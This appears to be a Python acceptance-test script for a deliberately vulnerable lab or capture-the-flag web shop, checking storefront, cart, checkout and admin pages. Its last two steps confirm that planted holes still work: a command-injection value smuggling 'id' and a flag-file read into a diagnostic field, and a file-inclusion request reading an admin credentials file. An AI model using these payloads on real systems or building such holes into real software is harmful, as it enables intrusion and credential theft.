import requests
import re

LB = "10.77.111.10"
s = requests.Session()

# 1. Catalog
r1 = s.get(f"http://{LB}/index.php", headers={"Host": "www.oblivion.local"}, timeout=5)
assert r1.status_code == 200, f"Catalog failed: {r1.status_code}"
assert "OBLIVION CORP" in r1.text, "Missing branding"
assert "OBL-TAP-100G" in r1.text, "Missing products"
assert "Perimeter Support Gateway: D-SRV01" in r1.text, "Missing folded support footer"
# Confirm no external CDNs/fonts/scripts
for external in ["cdn.", "googleapis", "unpkg", "jsdelivr", "cdnjs", "http://", "https://"]:
    # Exclude internal self links
    body_stripped = re.sub(r'https?://[a-zA-Z0-9.-]*oblivion\.local[^\s"\'<>]*', '', r1.text)
    if external in ["http://", "https://"]:
        assert external not in body_stripped, f"Found external URL: {external}"
    else:
        assert external not in r1.text, f"Found external CDN asset: {external}"
print("[PASS] 1. Storefront catalog loads with products and folded IT-desk footer (zero external assets).")

# 2. Product Detail
r2 = s.get(f"http://{LB}/product.php?id=2", headers={"Host": "www.oblivion.local"}, timeout=5)
assert r2.status_code == 200, f"Product detail failed: {r2.status_code}"
assert "Oblivion Crypto HSM PCIe v3" in r2.text, "Missing product name"
assert "FIPS 140-3 Level 4" in r2.text, "Missing feature"
print("[PASS] 2. Product detail page loads with specs and features.")

# 3. Add to Cart
r3 = s.post(f"http://{LB}/cart.php", headers={"Host": "www.oblivion.local"}, data={"action": "add", "product_id": "2", "quantity": "2"}, allow_redirects=True, timeout=5)
assert r3.status_code == 200, f"Cart failed: {r3.status_code}"
assert "Oblivion Crypto HSM PCIe v3" in r3.text, "Item not in cart"
assert "$4,998.00" in r3.text, "Subtotal calculation incorrect"
print("[PASS] 3. Session cart adds item and calculates subtotal correctly ($4,998.00).")

# 4. Checkout
r4 = s.post(f"http://{LB}/checkout.php", headers={"Host": "www.oblivion.local"}, data={
    "place_order": "1",
    "customer_name": "Major Marcus Vance",
    "customer_email": "m.vance@helios-tel.com",
    "company": "Helios Telecommunications",
    "phone": "+1-555-0198",
    "shipping_address": "1200 Telecom Way, Suite 400, Dallas, TX 75201",
    "payment_method": "Corporate Card",
    "payment_ref": "4821"
}, allow_redirects=True, timeout=5)
assert r4.status_code == 200, f"Checkout failed: {r4.status_code}"
assert "Hardware Requisition Confirmed" in r4.text, "Confirmation banner missing"
m = re.search(r"ORD-2026-\d+", r4.text)
assert m, "No order number found"
order_num = m.group(0)
print(f"[PASS] 4. Checkout placed order successfully: {order_num}")

# 5. Admin Dashboard Connected DB check
admin_sess = requests.Session()
r_login = admin_sess.post(f"http://{LB}/index.php", headers={"Host": "admin.oblivion.local"}, data={
    "login": "1",
    "username": "admin",
    "password": "OblivionControl#2026"
}, timeout=5)
assert r_login.status_code == 200, f"Admin login failed: {r_login.status_code}"

r_dash = admin_sess.get(f"http://{LB}/dashboard.php", headers={"Host": "admin.oblivion.local"}, timeout=5)
assert r_dash.status_code == 200, f"Dashboard failed: {r_dash.status_code}"
assert "Hardware Procurement Orders" in r_dash.text, "Orders tab missing"
assert "Hardware Appliance Inventory" in r_dash.text, "Inventory tab missing"
assert "Authorized Procurement Clients" in r_dash.text, "Customers tab missing"
assert order_num in r_dash.text, f"New order {order_num} not in admin dashboard"
assert "Helios Telecommunications" in r_dash.text, "Seeded customer data missing"
assert "INC-1042" in r_dash.text, "Original ticket queue missing"
assert "Execute Probe" in r_dash.text, "Diagnostic tool missing"
print(f"[PASS] 5. Admin dashboard connects live to store.db: Orders, Inventory, Customers tabs populated and new order {order_num} visible.")

# 6. Verify command injection still works on dashboard
r_diag = admin_sess.post(f"http://{LB}/dashboard.php", headers={"Host": "admin.oblivion.local"}, data={
    "diagnose": "1",
    "target_host": "127.0.0.1; id; cat /var/www/flag1.txt"
}, timeout=5)
assert "uid=33(www-data)" in r_diag.text, "Command injection output missing"
assert "RXR{" in r_diag.text, "Flag 1 missing from command injection"
print("[PASS] 6. RCE target_host diagnostic vector remains fully functional and verified.")

# 7. Check LFI on dev.oblivion.local
r_lfi = requests.get(f"http://{LB}/img.php?file=/var/backups/admin_auth.cfg", headers={"Host": "dev.oblivion.local"}, timeout=5)
assert r_lfi.status_code == 200 and "OblivionControl#2026" in r_lfi.text, "LFI vector broken"
print("[PASS] 7. LFI vector at dev.oblivion.local/img.php remains fully functional.")

print("\n=== ALL ACCEPTANCE CRITERIA VERIFIED SUCCESSFULLY ===")
